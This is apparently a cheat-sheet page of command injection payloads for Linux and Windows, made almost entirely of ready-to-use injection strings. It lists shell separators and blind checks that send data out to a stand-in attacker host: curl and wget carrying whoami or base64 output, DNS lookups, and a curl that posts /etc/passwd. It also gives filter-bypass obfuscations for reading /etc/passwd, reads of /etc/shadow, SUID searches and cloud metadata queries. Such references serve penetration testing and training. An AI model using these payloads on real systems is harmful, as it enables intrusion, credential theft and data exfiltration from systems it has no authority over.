---
title: "Command Injection Cheat Sheet: Linux and Windows Payloads"
description: >-
  Command injection payloads for Linux and Windows, covering shell separators, blind execution, output handling and input-filter bypasses.
icon: terminal
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Command Injection

## Command Injection — Shell Contexts & Blind Checks

{% hint style="info" %}
**What is Command Injection?**

Command injection occurs when application input becomes part of a command interpreted by a shell. Separators, quotes, substitutions, and argument parsing determine whether input remains data or becomes executable syntax. Shell injection and option injection are different cases: a program can accept dangerous options even when no shell is involved.
{% endhint %}

<details open>

<summary>Command Separators</summary>

{% code title="Linux" overflow="wrap" %}
```text
; id
```
{% endcode %}

{% code title="Both" overflow="wrap" %}
```text
| id
```
{% endcode %}

{% code title="Both" overflow="wrap" %}
```text
|| id
```
{% endcode %}

{% code title="Both" overflow="wrap" %}
```text
& id
```
{% endcode %}

{% code title="Both" overflow="wrap" %}
```text
&& id
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```text
$(id)
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```text
`id`
```
{% endcode %}

{% code title="Both" overflow="wrap" %}
```text
%0aid
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```text
\nid
```
{% endcode %}

</details>

<details open>

<summary>Blind Injection (No Output)</summary>

{% code title="Linux" overflow="wrap" %}
```text
; sleep 5
```
{% endcode %}

{% code title="Windows" overflow="wrap" %}
```text
& timeout /T 5
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```text
; ping -c 5 LHOST
```
{% endcode %}

{% code title="Windows" overflow="wrap" %}
```text
& ping -n 5 LHOST
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```text
; curl http://LHOST/$(whoami)
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```text
; wget http://LHOST/$(id|base64)
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```text
; nslookup $(whoami).LHOST
```
{% endcode %}

{% code title="Windows" overflow="wrap" %}
```text
& nslookup %USERNAME%.LHOST
```
{% endcode %}

{% code title="Linux" overflow="wrap" %}
```text
| curl http://LHOST -d @/etc/passwd
```
{% endcode %}

</details>

<details open>

<summary>Filter Bypass</summary>

{% code title="Quote insertion bypass" overflow="wrap" %}
```text
c'a't /etc/passwd
```
{% endcode %}

{% code title="Backslash insertion bypass" overflow="wrap" %}
```text
c\at /etc/passwd
```
{% endcode %}

{% code title="Empty variable bypass" overflow="wrap" %}
```text
ca$@t /etc/passwd
```
{% endcode %}

{% code title="Wildcard character bypass" overflow="wrap" %}
```text
/bin/c?t /etc/passwd
```
{% endcode %}

{% code title="Full wildcard bypass for cat /etc/passwd" overflow="wrap" %}
```text
/???/??t /???/??????
```
{% endcode %}

{% code title="$IFS as space substitute" overflow="wrap" %}
```text
cat${IFS}/etc/passwd
```
{% endcode %}

{% code title="$IFS without braces" overflow="wrap" %}
```text
cat$IFS/etc/passwd
```
{% endcode %}

{% code title="Brace expansion bypass" overflow="wrap" %}
```text
{cat,/etc/passwd}
```
{% endcode %}

{% code title="Hex-encoded space in variable" overflow="wrap" %}
```text
X=$'cat\x20/etc/passwd'&&$X
```
{% endcode %}

{% code title="Chained $IFS bypass" overflow="wrap" %}
```text
echo${IFS}$(cat${IFS}/etc/passwd)
```
{% endcode %}

{% code title="Backslash in every character" overflow="wrap" %}
```text
w\h\o\a\m\i
```
{% endcode %}

{% code title="Printf hex-encoded command" overflow="wrap" %}
```text
$(printf '\x63\x61\x74\x20\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64')
```
{% endcode %}

</details>

<details open>

<summary>Linux-Specific</summary>

{% code title="Read passwd file" overflow="wrap" %}
```text
; cat /etc/passwd
```
{% endcode %}

{% code title="Read shadow file (requires root)" overflow="wrap" %}
```text
; cat /etc/shadow
```
{% endcode %}

{% code title="List root directory" overflow="wrap" %}
```text
; ls -la /
```
{% endcode %}

{% code title="System information" overflow="wrap" %}
```text
; uname -a
```
{% endcode %}

{% code title="Environment variables" overflow="wrap" %}
```text
; env
```
{% endcode %}

{% code title="Find SUID binaries" overflow="wrap" %}
```text
; find / -perm -4000 2>/dev/null
```
{% endcode %}

{% code title="AWS metadata (SSRF chain)" overflow="wrap" %}
```text
; curl http://169.254.169.254/latest/meta-data/
```
{% endcode %}

</details>

<details open>

<summary>Windows-Specific</summary>

{% code title="Current user" overflow="wrap" %}
```text
& whoami
```
{% endcode %}

{% code title="Network configuration" overflow="wrap" %}
```text
& ipconfig
```
{% endcode %}

{% code title="Read hosts file" overflow="wrap" %}
```text
& type C:\Windows\System32\drivers\etc\hosts
```
{% endcode %}

{% code title="List users" overflow="wrap" %}
```text
& net user
```
{% endcode %}

{% code title="List admin group members" overflow="wrap" %}
```text
& net localgroup administrators
```
{% endcode %}

{% code title="System information" overflow="wrap" %}
```text
& systeminfo
```
{% endcode %}

{% code title="Running processes" overflow="wrap" %}
```text
& tasklist
```
{% endcode %}

{% code title="List user directories" overflow="wrap" %}
```text
& dir C:\Users
```
{% endcode %}

{% code title="PowerShell process list" overflow="wrap" %}
```text
& powershell -c "Get-Process"
```
{% endcode %}

</details>
